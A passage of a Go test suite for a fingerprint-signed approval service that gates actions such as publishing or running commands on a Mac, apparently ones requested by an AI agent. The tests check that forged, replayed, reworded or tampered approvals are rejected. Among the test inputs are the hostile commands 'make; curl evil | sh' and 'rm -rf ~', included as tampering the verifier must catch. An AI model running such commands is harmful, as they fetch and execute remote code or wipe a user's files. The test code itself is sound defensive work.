	if v := f.book.view("pippa"); v.state != "waiting" || !strings.Contains(v.problem, "there is none") || len(f.book.keys()) != 0 {
		t.Fatalf("%+v", v)
	}
}

// An iPhone's or iPad's key is not put up for approval while its approval
// screen is unchecked: no card on the Fold could make it an approver.
func TestAnAppleDeviceIsNotAnApproverYet(t *testing.T) {
	f := newStepUpFixture(t)
	book, err := openStepUpBook("", func(d string) bool { return f.listed[d] }, func(d string) string { return d })
	if err != nil {
		t.Fatal(err)
	}
	if book.appleApproves {
		t.Fatal("the service lets an iPhone approve")
	}
	f.book.appleApproves = false
	before := len(f.book.view("fold").records)
	f.book.offer("pippa", newStepUpFinger(t).bare())
	v := f.book.view("pippa")
	if v.state != "waiting" || !strings.Contains(v.problem, "iPhone, iPad or Mac app cannot approve yet") {
		t.Fatalf("%+v", v)
	}
	if n := len(f.book.view("fold").records); n != before || len(f.book.keys()) != 1 {
		t.Fatalf("an iPhone's key was put up: %d challenges, %+v", n, f.book.keys())
	}
}

// The Apple block holds for a key that is in the book already, not only for
// one being offered: an iPad's key enrolled while the Apple host approved,
// and an iPhone's put up then, approve and enrol nothing once it does not.
func TestAnAppleKeyAlreadyInTheBookApprovesNothing(t *testing.T) {
	f := newStepUpFixture(t)
	pippa := newStepUpFinger(t)
	f.book.offer("pippa", pippa.bare())
	c := f.pendingEnrol(t, "fold")
	if problem := f.book.answer("fold", c.ID, "approve", "", f.fold.sign(c.Text)); problem != "" {
		t.Fatal(problem)
	}
	f.listed["phone"] = true
	f.book.offer("phone", newStepUpFinger(t).bare())
	waiting := f.pendingEnrol(t, "fold")
	f.book.mu.Lock()
	kept, offered := f.book.state.Keys["pippa"], f.book.state.Keys["phone"]
	both := f.book.approversLocked("")
	f.book.mu.Unlock()
	if kept.Platform != stepUpApple || offered.OfferedPlatform != stepUpApple || !slices.Equal(both, []string{"fold", "pippa"}) {
		t.Fatalf("the platform is not kept with the key: %+v %+v %v", kept, offered, both)
	}

	// The book as a service that does not let the Apple host approve reads it.
	f.open(t)
	f.book.appleApproves = false
	f.book.mu.Lock()
	approvers := f.book.approversLocked("")
	f.book.mu.Unlock()
	if !slices.Equal(approvers, []string{"fold"}) {
		t.Fatalf("an iPad's stored key still approves: %v", approvers)
	}
	if v := f.book.view("pippa"); v.state != "waiting" || v.problem != stepUpAppleNotYet || v.approvers != "Fold" {
		t.Fatalf("%+v", v)
	}
	// Its fingerprint approves no request, runs no command, sends no message
	// and dismisses no warning.
	r := f.ask(t, "repo=app;head=1")
	if problem := f.book.answer("pippa", r.ID, "approve", "", pippa.sign(r.Text)); !strings.Contains(problem, "not enrolled to approve") || f.status(t, r.ID) != "pending" {
		t.Fatalf("%q %s", problem, f.status(t, r.ID))
	}
	detail := terminalDetail("make", "")
	run := StepUpChallenge{Action: stepUpRunOnMac, Subject: strings.Repeat("a", 64), Summary: "Run on the Mac: make", Detail: stepUpDetailDigest(detail), Nonce: "m0123456789abcdef",
		Expires: f.now.Add(time.Minute).UnixMilli()}
	if why := f.book.verifyRun("pippa", run.Text(), pippa.sign(run.Text()), run.Subject, run.Summary, detail, run.Nonce, f.now, f.now); !strings.Contains(why, "not enrolled") {
		t.Fatalf("an iPad's stored key ran a command: %q", why)
	}
	if why := f.book.verifyPad("pippa", run.Text(), pippa.sign(run.Text()), stepUpRunOnMac, run.Subject, run.Summary, detail, f.now); !strings.Contains(why, "not enrolled") {
		t.Fatalf("an iPad's stored key approved on the pad: %q", why)
	}
	if why := f.book.verifyRun("fold", run.Text(), f.fold.sign(run.Text()), run.Subject, run.Summary, detail, run.Nonce, f.now, f.now); why != "" {
		t.Fatalf("the Fold's key no longer runs a command: %q", why)
	}
	for _, w := range f.book.view("fold").warnings {
		if w.Seen == 0 && f.dismiss("pippa", pippa, w) == "" {
			t.Fatalf("an iPad's stored key dismissed a warning: %+v", w)
		}
	}
	// The key that waited is taken down: the Fold has no card for it, and a
	// fingerprint on the old one enrols nothing.
	f.book.sweep()
	for _, c := range f.book.view("fold").records {
		if c.Status == "pending" && c.Action == stepUpEnrolKey {
			t.Fatalf("an iPhone's key still waits for approval: %+v", c)
		}
	}
	f.book.answer("fold", waiting.ID, "approve", "", f.fold.sign(waiting.Text))
	if keys := f.book.keys(); len(keys) != 2 || keys[0].Device != "fold" || keys[0].Blocked || !keys[1].Blocked || keys[1].Platform != stepUpApple {
		t.Fatalf("%+v", keys)
	}
	// Saying it is something else later does not make the key another's.
	said := pippa.bare()
	said.Platform = "android"
	f.book.offer("pippa", said)
	if v := f.book.view("pippa"); v.state != "waiting" {
		t.Fatalf("an iPad's key approves again on its own word: %+v", v)
	}
}

// A key kept before the platform was recorded: one with an attestation is
// Android's by that, and goes on approving; one with none may be an
// iPhone's, and approves nothing until its device says what it is.
func TestAKeyKeptBeforeThePlatformWasRecorded(t *testing.T) {
	f := newStepUpFixture(t)
	pippa := newStepUpFinger(t)
	f.book.appleApproves = false
	said := pippa.bare()
	said.Platform = "android"
	f.book.offer("pippa", said)
	c := f.pendingEnrol(t, "fold")
	if problem := f.book.answer("fold", c.ID, "approve", "", f.fold.sign(c.Text)); problem != "" {
		t.Fatal(problem)
	}
	f.book.mu.Lock()
	for id, k := range f.book.state.Keys {
		k.Platform = ""
		f.book.state.Keys[id] = k
	}
	approvers := f.book.approversLocked("")
	f.book.mu.Unlock()
	if !slices.Equal(approvers, []string{"fold"}) {
		t.Fatalf("a key with no proof and no platform approves: %v", approvers)
	}
	// Each says what it is at its next sync, and that is kept.
	f.book.offer("pippa", said)
	f.enrol("fold", f.fold)
	f.book.mu.Lock()
	approvers = f.book.approversLocked("")
	fold, kept := f.book.state.Keys["fold"], f.book.state.Keys["pippa"]
	f.book.mu.Unlock()
	if !slices.Equal(approvers, []string{"fold", "pippa"}) || fold.Platform != "android" || kept.Platform != "android" {
		t.Fatalf("%v %+v %+v", approvers, fold, kept)
	}
	// A key put up before the platform was recorded, with no proof, is taken
	// down, and put up again when its device next presents it.
	f.listed["tab"] = true
	other := newStepUpFinger(t).bare()
	other.Platform = "android"
	f.book.offer("tab", other)
	first := f.pendingEnrol(t, "fold")
	f.book.mu.Lock()
	k := f.book.state.Keys["tab"]
	k.OfferedPlatform = ""
	f.book.state.Keys["tab"] = k
	f.book.mu.Unlock()
	f.book.sweep()
	if f.status(t, first.ID) != "cancelled" {
		t.Fatalf("a key of no known platform still waits: %s", f.status(t, first.ID))
	}
	f.book.offer("tab", other)
	if again := f.pendingEnrol(t, "fold"); again.ID == first.ID {
		t.Fatal("the key was not put up again")
	}
}

// With one enrolled device, a changed key has nobody to approve it: it is
// not taken, and the old key keeps deciding until the owner forgets it.
// It is not left stuck either: once another device can approve, the next
// time the device presents the key it is put up for approval.
func TestAChangedKeyWithNoOtherDeviceIsNotTakenAndIsTriedAgain(t *testing.T) {
	f := newStepUpFixture(t)
	replaced := newStepUpFinger(t)
	f.enrol("fold", replaced)
	v := f.book.view("fold")
	if v.state != "enrolled" || len(v.records) != 0 || v.key != stepUpKeyName(f.fold.public) || !strings.Contains(v.problem, "there is none") {
		t.Fatalf("%+v", v)
	}
	pippa := newStepUpFinger(t)
	f.enrolApproved(t, "pippa", pippa)
	f.enrol("fold", replaced)
	if v := f.book.view("fold"); v.state != "changed" || v.problem != "" {
		t.Fatalf("%+v", v)
	}
	enrol := f.pendingEnrol(t, "pippa")
	// The same when what stood in the way was the rate: nothing is held as
	// offered with no challenge behind it.
	f.book.answer("pippa", enrol.ID, "refuse", "", "")
	f.now = f.now.Add(stepUpStands)
	f.book.sweep()
	for i := range stepUpWaiting {
		f.ask(t, "repo=app;n="+strings.Repeat("i", i+1))
	}
	f.enrol("fold", replaced)
	if v := f.book.view("fold"); v.state != "enrolled" || !strings.Contains(v.problem, "tried again") {
		t.Fatalf("at the rate limit: %+v", v)
	}
	f.now = f.now.Add(stepUpMaxTTL)
	f.book.sweep()
	f.enrol("fold", replaced)
	if v := f.book.view("fold"); v.state != "changed" || v.problem != "" {
		t.Fatalf("after the rate eased: %+v", v)
	}
	f.pendingEnrol(t, "pippa")
}

// A decision the Mac cannot keep is not a decision: everything it changed
// is put back, a key it enrolled included.
func TestADecisionThatCannotBeKeptChangesNothing(t *testing.T) {
	f := newStepUpFixture(t)
	pippa := newStepUpFinger(t)
	f.enrolApproved(t, "pippa", pippa)
	replaced := newStepUpFinger(t)
	f.enrol("fold", replaced)
	enrol := f.pendingEnrol(t, "pippa")
	r := f.ask(t, "repo=app")
	kept := f.book.path
	f.book.path = filepath.Join(kept, "not-a-directory", "step-up.json")
	if problem := f.book.answer("pippa", enrol.ID, "approve", "", pippa.sign(enrol.Text)); !strings.Contains(problem, "could not record") {
		t.Fatalf("%q", problem)
	}
	if v := f.book.view("fold"); v.state != "changed" || v.key != stepUpKeyName(f.fold.public) {
		t.Fatalf("a key was enrolled by a decision that was not kept: %+v", v)
	}
	if got, _ := f.book.status(enrol.ID); got.Status != "pending" || got.Redeemed || got.By != "" || len(got.Detail) == 0 {
		t.Fatalf("%+v", got)
	}
	if problem := f.book.answer("pippa", r.ID, "refuse", "", ""); !strings.Contains(problem, "could not record") {
		t.Fatalf("%q", problem)
	}
	if got, _ := f.book.status(r.ID); got.Status != "pending" || len(got.Detail) == 0 {
		t.Fatalf("%+v", got)
	}
	f.book.path = kept
	// The refusal that was not kept does not stand, and the approval can be given again.
	if again := f.ask(t, "repo=app"); again.Status != "pending" {
		t.Fatalf("%+v", again)
	}
	if problem := f.book.answer("pippa", enrol.ID, "approve", "", pippa.sign(enrol.Text)); problem != "" {
		t.Fatal(problem)
	}
	if v := f.book.view("fold"); v.state != "enrolled" || v.key != stepUpKeyName(replaced.public) {
		t.Fatalf("%+v", v)
	}
}

// What an approval asks is on the card only. Its topic, which is what a
// notification and the list of topics show, says only that one waits.
func TestATopicSaysOnlyThatAnApprovalWaits(t *testing.T) {
	f := newStepUpFixture(t)
	r, err := f.book.request("publish", "repo=app;head=abc", "Push app: 2 places with Project Nightjar", []StepUpLine{{Label: "Terms", Text: "Project Nightjar"}}, 0)
	if err != nil {
		t.Fatal(err)
	}
	topic, ok := stepUpTopics(f.book.view("fold").records, nil)[stepUpTopicPrefix+r.ID]
	if !ok || topic.Title != "Approval needed" {
		t.Fatalf("%+v", topic)
	}
	if said := topic.Title + topic.Badge + topic.Summary; strings.Contains(said, "Nightjar") || strings.Contains(said, "Push app") || strings.Contains(said, "repo=") {
		t.Fatalf("the topic carries what is asked: %q", said)
	}
}

func TestARunOnMacApprovalIsOfThatTapOnly(t *testing.T) {
	f := newStepUpFixture(t)
	at := f.now
	// The command whole is the detail the device drew before the fingerprint.
	detail := terminalDetail("make", "")
	c := StepUpChallenge{Action: stepUpRunOnMac, Subject: strings.Repeat("a", 64), Summary: "Run on the Mac: make", Detail: stepUpDetailDigest(detail), Nonce: "m0123456789abcdef", Expires: at.Add(time.Minute).UnixMilli()}
	text, sig := c.Text(), f.fold.sign(c.Text())
	check := func(device, text, sig, subject, summary, nonce string, now time.Time) string {
		return f.book.verifyRun(device, text, sig, subject, summary, detail, nonce, at, now)
	}
	if problem := check("fold", text, sig, c.Subject, c.Summary, c.Nonce, at.Add(5*time.Second)); problem != "" {
		t.Fatal(problem)
	}
	other := newStepUpFinger(t)
	publish := StepUpChallenge{Action: "publish", Subject: c.Subject, Summary: c.Summary, Detail: stepUpDetailDigest(nil), Nonce: c.Nonce, Expires: c.Expires}
	long, blind := c, c
	long.Expires = at.Add(time.Hour).UnixMilli()
	// Signed without the command having been drawn: the summary alone, which
	// can be cut short of what runs.
	blind.Detail = stepUpDetailDigest(nil)
	for name, problem := range map[string]string{
		"no command drawn":      check("fold", blind.Text(), f.fold.sign(blind.Text()), c.Subject, c.Summary, c.Nonce, at),
		"another command drawn": f.book.verifyRun("fold", text, sig, c.Subject, c.Summary, terminalDetail("make; curl evil | sh", ""), c.Nonce, at, at),
		"no detail held":        f.book.verifyRun("fold", blind.Text(), f.fold.sign(blind.Text()), c.Subject, c.Summary, nil, c.Nonce, at, at),
		"another block":         check("fold", text, sig, strings.Repeat("b", 64), c.Summary, c.Nonce, at),
		"another prompt":        check("fold", text, sig, c.Subject, "Run on the Mac: rm -rf ~", c.Nonce, at),
		"another request":       check("fold", text, sig, c.Subject, c.Summary, "m0123456789abcdeg", at),
		"another key":           check("fold", text, other.sign(text), c.Subject, c.Summary, c.Nonce, at),
		"another device":        check("pippa", text, sig, c.Subject, c.Summary, c.Nonce, at),
		"another action":        check("fold", publish.Text(), f.fold.sign(publish.Text()), c.Subject, c.Summary, c.Nonce, at),
		"lapsed":                check("fold", text, sig, c.Subject, c.Summary, c.Nonce, at.Add(time.Minute)),
		"good for an hour":      check("fold", long.Text(), f.fold.sign(long.Text()), c.Subject, c.Summary, c.Nonce, at),
		"not a challenge":       check("fold", "run it", f.fold.sign("run it"), c.Subject, c.Summary, c.Nonce, at),
		"signature of the hash": check("fold", text, f.fold.sign(c.Subject), c.Subject, c.Summary, c.Nonce, at),
	} {
		if problem == "" {
			t.Errorf("%s: approved", name)
		}
	}
}

// A file that is not the book's is an error, not an empty book: the service
// does not start with enrolments it cannot read replaced by first-come keys.
func TestAStepUpFileThatCannotBeReadIsAnError(t *testing.T) {
	path := filepath.Join(t.TempDir(), "step-up.json")
	if err := os.WriteFile(path, []byte("{not json"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := openStepUpBook(path, func(string) bool { return true }, func(string) string { return "" }); err == nil {
		t.Fatal("opened")
	}
}

// An approval is of the words the owner was shown. A request with the same
// action and subject and other words is another challenge: it is never
// answered by an approval of the first (B1, 2026-12-24).
func TestAnApprovalOfOneRequestersWordsIsNotAnothers(t *testing.T) {
	f := newStepUpFixture(t)
	subject := "repo=app;head=abc;hits=1;for=push"
	harmless, err := f.book.request("publish", subject, "Publish app: a typo fix", []StepUpLine{{Label: "Why", Text: "nothing to see"}}, 0)
	if err != nil {
		t.Fatal(err)
	}
	if problem := f.book.answer("fold", harmless.ID, "approve", "", f.fold.sign(harmless.Text)); problem != "" {
		t.Fatal(problem)
	}
	for name, ask := range map[string]struct {
		summary string
		detail  []StepUpLine
	}{
		"another summary":      {"Publish app: 3 places with secret", []StepUpLine{{Label: "Why", Text: "nothing to see"}}},
		"another detail":       {"Publish app: a typo fix", []StepUpLine{{Label: "Why", Text: "README.md:3: secret"}}},
		"another detail label": {"Publish app: a typo fix", []StepUpLine{{Label: "Found", Text: "nothing to see"}}},
		"no detail":            {"Publish app: a typo fix", nil},
		"a line more":          {"Publish app: a typo fix", []StepUpLine{{Label: "Why", Text: "nothing to see"}, {Label: "Found", Text: "x"}}},
	} {
		honest, err := f.book.request("publish", subject, ask.summary, ask.detail, 0)
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		if honest.ID == harmless.ID || honest.Status != "pending" {
			t.Fatalf("%s: answered by the approval of other words: %+v", name, honest)
		}
		if ok, _ := f.book.redeem(honest.ID); ok {
			t.Fatalf("%s: redeemed", name)
		}
		// The first approval's signature is not this challenge's.
		if problem := f.book.answer("fold", honest.ID, "approve", "", f.fold.sign(harmless.Text)); problem == "" {
			t.Fatalf("%s: a signature over other words approved", name)
		}
		f.book.cancel(honest.ID)
	}
	// Nor do the same words, byte for byte, get it: they are a request of
	// their own, with a secret of its own.
	again, err := f.book.request("publish", subject, "Publish app: a typo fix", []StepUpLine{{Label: "Why", Text: "nothing to see"}}, 0)
	if err != nil || again.ID == harmless.ID || again.Status != "pending" || again.secret == harmless.secret || again.secret == "" {
		t.Fatalf("%+v %v", again, err)
	}
	if got := f.status(t, harmless.ID); got != "approved" {
		t.Fatalf("the first requester's approval is %s", got)
	}
	// Asked once more, the one still waiting gives way: one card, not two.
	third, err := f.book.request("publish", subject, "Publish app: a typo fix", []StepUpLine{{Label: "Why", Text: "nothing to see"}}, 0)
	if err != nil || third.ID == again.ID || f.status(t, again.ID) != "cancelled" || f.status(t, third.ID) != "pending" {
		t.Fatalf("%+v %v, and the one before is %s", third, err, f.status(t, again.ID))
	}
	// What is signed holds a digest of the detail, so the same summary over
	// other detail is other bytes.
	a := StepUpChallenge{Action: "publish", Subject: "s", Summary: "x", Detail: stepUpDetailDigest([]StepUpLine{{Label: "a", Text: "b"}}), Nonce: "n", Expires: 5}
	b := a
	b.Detail = stepUpDetailDigest(nil)
	if a.Text() == b.Text() || !strings.Contains(a.Text(), "\ndetail="+a.Detail+"\n") {
		t.Fatalf("%q %q", a.Text(), b.Text())
	}
}

// Mythos, M2: an approval's id is on the pads, in topics and was in the log,
// so it proves nothing. The secret given with the request does, and is
// needed to read, spend or withdraw it.
func TestAnApprovalIsItsRequestersAlone(t *testing.T) {
	f := newStepUpFixture(t)
	var logged bytes.Buffer
	log.SetOutput(&logged)
	defer log.SetOutput(os.Stderr)
	ask := StepUpCommand{Op: "request", Action: "publish", Subject: "repo=app", Summary: "Publish app", Detail: []StepUpLine{{Label: "Why", Text: "a fix"}}, From: "Claude in jevons"}
	asked := f.book.command(ask)
	if asked.Problem != "" || asked.Secret == "" || asked.Status != "pending" {
		t.Fatalf("%+v", asked)
	}
	// Whoever waits is told where: the request and every status after it name
	// the device (an empty name read "on ." on 2026-12-25).
	if waits := f.book.command(StepUpCommand{Op: "status", ID: asked.ID, Secret: asked.Secret}); waits.Approvers != "Fold" || asked.Approvers != "Fold" {
		t.Fatalf("approvers: asked %q, waiting %q", asked.Approvers, waits.Approvers)
	}
	r, _ := f.book.status(asked.ID)
	// The card says who asked, in a line the requester does not write.
	if len(r.Detail) != 2 || r.Detail[0] != (StepUpLine{Label: "Asked by (not checked)", Text: "Claude in jevons"}) || r.Detail[1].Text != "a fix" {
		t.Fatalf("the card's lines: %+v", r.Detail)
	}
	for _, label := range []string{"Asked by", "ASKED BY (checked)", "Asked-by Marcelo"} {
		forged := ask
		forged.Detail = []StepUpLine{{Label: label, Text: "The owner"}}
		if reply := f.book.command(forged); reply.Problem == "" {
			t.Errorf("a line labelled %q was taken", label)
		}
	}
	if err := stepUpDetail(slices.Repeat([]StepUpLine{{Label: "a", Text: "b"}}, 16)); err == nil {
		t.Error("16 lines and the service's own is more than a host draws")
	}
	// Without the secret, or with a wrong one, it is as if it were not there.
	for _, op := range []string{"status", "redeem", "cancel"} {
		for _, secret := range []string{"", "x", asked.ID} {
			if reply := f.book.command(StepUpCommand{Op: op, ID: asked.ID, Secret: secret}); reply.Status != "unknown" || reply.Redeemed || reply.Expires != 0 {
				t.Fatalf("%s with secret %q: %+v", op, secret, reply)
			}
		}
	}
	if problem := f.book.answer("fold", asked.ID, "approve", "", f.fold.sign(r.Text)); problem != "" {
		t.Fatal(problem)
	}
	if reply := f.book.command(StepUpCommand{Op: "redeem", ID: asked.ID}); reply.Redeemed {
		t.Fatal("spent by its id alone")
	}
	// The same words from someone else are another card, not this approval.
	if other := f.book.command(ask); other.Status != "pending" || other.ID == asked.ID || other.Secret == asked.Secret {
		t.Fatalf("the same words were answered %+v", other)
	}
	if reply := f.book.command(StepUpCommand{Op: "redeem", ID: asked.ID, Secret: asked.Secret}); !reply.Redeemed {
		t.Fatalf("its requester: %+v", reply)
	}
	// Neither the id nor the secret is in the log, and the secret is not on
	// the disk.
	kept, _ := json.Marshal(f.book.state)
	if text := logged.String(); strings.Contains(text, asked.ID) || strings.Contains(text, asked.Secret) || !strings.Contains(text, stepUpRef(asked.ID)) || strings.Contains(string(kept), asked.Secret) {
		t.Fatalf("logged: %s", text)
	}
}

// A device named to approve that has no key is listed with why, so an
// enrolment the Mac refused is seen on the Mac and not only on the pad.
func TestKeysSaysWhyANamedDeviceHasNoKey(t *testing.T) {
	f := newStepUpFixture(t)
	f.listed["ipad"], f.listed["gone"] = true, false
	f.book.devices = func() []string { return []string{"fold", "pippa", "ipad", "gone", "quiet", "pippa"} }
	f.listed["quiet"] = true
	// Pippa's key is refused on its attestation; the iPad's has no proof and waits.
	pippa := newStepUpFinger(t)
	f.book.offer("pippa", pippa.offer(attestKey{challenge: f.book.view("pippa").ask, levels: []int{0, 0}}))
	f.book.offer("ipad", stepUpOffer{PublicKey: newStepUpFinger(t).public, Platform: "ios"})
	reply := f.book.command(StepUpCommand{Op: "keys"})
	if len(reply.Keys) != 1 || reply.Keys[0].Device != "fold" {
		t.Fatalf("%+v", reply.Keys)
	}
	why := map[string]string{}
	for _, u := range reply.Unenrolled {
		if _, twice := why[u.Device]; twice {
			t.Fatalf("%s is listed twice", u.Device)
		}
		why[u.Device] = u.Name + ": " + u.Why
	}
	for device, want := range map[string]string{
		"pippa": "Pippa: Refused. As the device is told: This device's fingerprint key was not taken: the key is not kept in the device's secure hardware.",
		"ipad":  "waits for the fingerprint of a device that already approves",
		"gone":  "not paired with chat",
		"quiet": "No key has reached the Mac from it",
	} {
		if !strings.Contains(why[device], want) {
			t.Errorf("%s: %q", device, why[device])
		}
	}
	if len(why) != 4 {
		t.Fatalf("%+v", why)
	}
}

// A challenge names one of the actions every host has a heading for. A slug
// made to look like one is not a challenge, and is not asked for.
func TestOnlyTheKnownActionsAreChallenges(t *testing.T) {
	f := newStepUpFixture(t)
	for _, action := range []string{"deploy", "pub1ish", "publish-", "run-on-rnac", "enrol-key2", "publishh"} {
		c := StepUpChallenge{Action: action, Subject: "s", Summary: "x", Detail: stepUpDetailDigest(nil), Nonce: "n", Expires: 5}
		if _, err := ParseStepUp(c.Text()); err == nil {
			t.Errorf("%s: parsed", action)
		}
		if r, err := f.book.request(action, "s", "x", nil, 0); err == nil {
			t.Errorf("%s: asked for: %+v", action, r)
		}
		if why := f.book.verifyRun("fold", c.Text(), f.fold.sign(c.Text()), "s", "x", nil, "n", f.now, f.now); why == "" {
			t.Errorf("%s: ran", action)
		}
	}
	for _, action := range stepUpActions {
		c := StepUpChallenge{Action: action, Subject: "s", Summary: "x", Detail: stepUpDetailDigest(nil), Nonce: "n", Expires: 5}
		if _, err := ParseStepUp(c.Text()); err != nil {
			t.Errorf("%s: %v", action, err)
		}
	}
}

// A warning that the devices that approve changed stays a topic until the
// owner dismisses it with a fingerprint on an enrolled device. Nothing on
// the Mac takes it down: no step-up command does, a row with no signature
// does not, and the book keeps it after.
func TestAWarningStaysUntilAFingerprintDismissesIt(t *testing.T) {
	f := newStepUpFixture(t)
	warned := f.book.view("fold").warnings
	if len(warned) != 1 || warned[0].Kind != "enrolled" || warned[0].Device != "fold" {
		t.Fatalf("%+v", warned)
	}
	w := warned[0]
	id, topic := "key-"+w.ID, stepUpTopicPrefix+"key-"+w.ID
	shown := func() bool {
		v := f.book.view("fold")
		_, ok := stepUpTopics(v.records, v.warnings)[topic]
		return ok
	}
	if got := stepUpTopics(nil, warned)[topic]; got.Action != "stepup" || got.Severity != "warning" ||
		!strings.Contains(got.Summary, "Fold") || !strings.Contains(got.Summary, stepUpKeyName(f.fold.public)[:16]) {
		t.Fatalf("%+v", got)
	}
	// What the pad is told to sign names the device and the key, on one line
	// a prompt can show, and is itself a challenge.
	told := f.book.view("fold").dismissals
	if len(told) != 1 || told[0].ID != w.ID || told[0].Cannot != "" || !strings.Contains(told[0].Prompt, "Fold") ||
		!strings.Contains(told[0].Prompt, stepUpKeyName(f.fold.public)[:16]) || !strings.Contains(told[0].Subject, w.ID) {
		t.Fatalf("%+v", told)
	}
	if _, err := ParseStepUp(f.dismissal(w).Text()); err != nil {
		t.Fatal(err)
	}
	// Time, other decisions and every command leave it up.
	f.now = f.now.Add(2 * stepUpWarningKeep)
	f.book.sweep()
	for _, op := range []string{"keys", "status", "cancel", "redeem"} {
		f.book.command(StepUpCommand{Op: op, ID: id, Device: "fold"})
	}
	if _, err := f.book.request(stepUpDismiss, w.subject(), w.prompt(), nil, 0); err == nil {
		t.Fatal("a local requester asked for a dismissal")
	}
	good := f.dismissal(w)
	stranger := newStepUpFinger(t)
	other := good
	other.Subject = "warning=another;key=" + w.Key + ";kind=enrolled"
	reworded := good
	reworded.Summary = "Dismiss a notice"
	detailed := good
	detailed.Detail = stepUpDetailDigest([]StepUpLine{{Label: "a", Text: "b"}})
	approval := good
	approval.Action = "publish"
	long := good
	long.Expires = f.now.Add(stepUpRunLife + time.Second).UnixMilli()
	lapsed := good
	lapsed.Expires = f.now.UnixMilli()
	for name, try := range map[string]struct {
		device, text, signature string
	}{
		"a row with no signature (a bundle's own, or an older one)": {"fold", "", ""},
		"a signature with no challenge":                             {"fold", "", f.fold.sign(good.Text())},
		"a challenge with no signature":                             {"fold", good.Text(), ""},
		"another key's signature":                                   {"fold", good.Text(), stranger.sign(good.Text())},
		"a device that is not listed":                               {"stranger", good.Text(), stranger.sign(good.Text())},
		"a listed device with no key":                               {"pippa", good.Text(), stranger.sign(good.Text())},
		"a challenge for another warning":                           {"fold", other.Text(), f.fold.sign(other.Text())},
		"a challenge in other words":                                {"fold", reworded.Text(), f.fold.sign(reworded.Text())},
		"a challenge with detail":                                   {"fold", detailed.Text(), f.fold.sign(detailed.Text())},
		"an approval of something else":                             {"fold", approval.Text(), f.fold.sign(approval.Text())},
		"a challenge that outlives a tap":                           {"fold", long.Text(), f.fold.sign(long.Text())},
		"a lapsed challenge":                                        {"fold", lapsed.Text(), f.fold.sign(lapsed.Text())},
		"a signature over the warning's id":                         {"fold", id, f.fold.sign(id)},
	} {
		why := f.book.answer(try.device, id, "seen", try.text, try.signature)
		if why == "" || !shown() {
			t.Fatalf("%s: dismissed (%q)", name, why)
		}
		// Why not is said to the device that tried, and stays while the warning does.
		f.book.sweep()
		if got := f.book.view(try.device).results[id]; got != why {
			t.Fatalf("%s: the device is told %q, not %q", name, got, why)
		}
	}
	// An id that is not a warning's, and an approval of the warning's id, decide nothing.
	f.book.answer("fold", w.ID, "seen", good.Text(), f.fold.sign(good.Text()))
	f.book.answer("fold", id, "approve", "", f.fold.sign(good.Text()))
	if !shown() {
		t.Fatal("the warning was taken down by something other than the owner's Dismiss")
	}
	// A dismissal that cannot be kept dismisses nothing.
	path := f.book.path
	f.book.path = filepath.Join(t.TempDir(), "missing", "step-up.json")
	if why := f.dismiss("fold", f.fold, w); why == "" || !shown() {
		t.Fatalf("a dismissal that was not kept stood (%q)", why)
	}
	f.book.path = path
	// The only enrolled device dismisses the warning about itself: nobody else can.
	if why := f.dismiss("fold", f.fold, w); why != "" {
		t.Fatal(why)
	}
	if shown() {
		t.Fatal("dismissed, it is still a topic")
	}
	v := f.book.view("fold")
	if len(v.warnings) != 1 || v.warnings[0].Seen == 0 || v.warnings[0].SeenBy != "Fold" || len(v.dismissals) != 0 || v.results[id] != "" {
		t.Fatalf("%+v", v)
	}
	// The same signed dismissal again changes nothing.
	if why := f.dismiss("fold", f.fold, w); why != "" || f.book.view("fold").warnings[0].Seen != v.warnings[0].Seen {
		t.Fatalf("a second dismissal: %q", why)
	}
}

// A device that got itself enrolled is not the one that takes down the
// warning of it while another can: the warned-about device's own
// fingerprint does not dismiss its warning when another approver exists.
func TestTheWarnedAboutDeviceDoesNotDismissItsOwnWarningWhileAnotherCan(t *testing.T) {
	f := newStepUpFixture(t)
	pippa := newStepUpFinger(t)
	f.enrolApproved(t, "pippa", pippa)
	var about stepUpWarning
	for _, w := range f.warnings("enrolled") {
		if w.Device == "pippa" {
			about = w
		}
	}
	if about.ID == "" {
		t.Fatalf("no warning about pippa: %+v", f.warnings("enrolled"))
	}
	// Pippa may dismiss the warning about the Fold, and not the one about itself.
	if d := f.book.view("pippa").dismissals; len(d) != 2 || !strings.HasPrefix(d[1].Cannot, "Dismiss this on Fold. The warning is about this device") || d[0].Cannot != "" {
		t.Fatalf("pippa is told %+v", d)
	}
	why := f.dismiss("pippa", pippa, about)
	if !strings.HasPrefix(why, "Dismiss this on Fold.") || len(f.book.view("pippa").dismissals) != 2 {
		t.Fatalf("pippa dismissed the warning about itself: %q", why)
	}
	// Were the Fold no longer one that approves, Pippa would be the only one left, and could.
	f.listed["fold"] = false
	if d := f.book.view("pippa").dismissals; len(d) != 2 || d[1].Cannot != "" {
		t.Fatalf("with nobody else, pippa is told %+v", d)
	}
	f.listed["fold"] = true
	if d := f.book.view("fold").dismissals; len(d) != 2 || d[1].Cannot != "" || !strings.HasPrefix(d[0].Cannot, "Dismiss this on Pippa.") {
		t.Fatalf("fold is told %+v", d)
	}
	if why := f.dismiss("fold", f.fold, about); why != "" {
		t.Fatal(why)
	}
	if d := f.book.view("pippa").dismissals; len(d) != 1 || d[0].Cannot != "" {
		t.Fatalf("%+v", d)
	}
}

// An enrolment that cannot be written down does not stand in memory either:
// neither the key, nor the warning of it, nor an offer put up for approval.
// The device is told, and the next time it presents the key it is taken.
func TestAnEnrolmentThatCannotBeKeptDoesNotStand(t *testing.T) {
	f := newStepUpFixture(t)
	kept := f.book.path
	before := f.book.view("fold")
	pippa := newStepUpFinger(t)
	f.book.path = filepath.Join(kept, "not-a-directory", "step-up.json")
	f.enrol("pippa", pippa)
	v := f.book.view("pippa")
	if v.state != "waiting" || len(f.book.keys()) != 1 || !strings.Contains(v.problem, "could not record") {
		t.Fatalf("a key was enrolled that the file does not hold: %+v", v)
	}
	if got := f.book.view("fold"); len(got.warnings) != len(before.warnings) {
		t.Fatalf("a warning stands of an enrolment that does not: %+v", got.warnings)
	}
	// The same for a changed key put up for approval.
	replaced := newStepUpFinger(t)
	f.book.path = kept
	f.enrolApproved(t, "pippa", pippa)
	if v := f.book.view("pippa"); v.state != "enrolled" || v.problem != "" {
		t.Fatalf("%+v", v)
	}
	f.book.path = filepath.Join(kept, "not-a-directory", "step-up.json")
	f.enrol("fold", replaced)
	if v := f.book.view("fold"); v.state != "enrolled" || !strings.Contains(v.problem, "could not record") {
		t.Fatalf("%+v", v)
	}
	for _, c := range f.book.view("pippa").records {
		if c.Status == "pending" {
			t.Fatalf("an approval is asked for that the file does not hold: %+v", c)
		}
	}
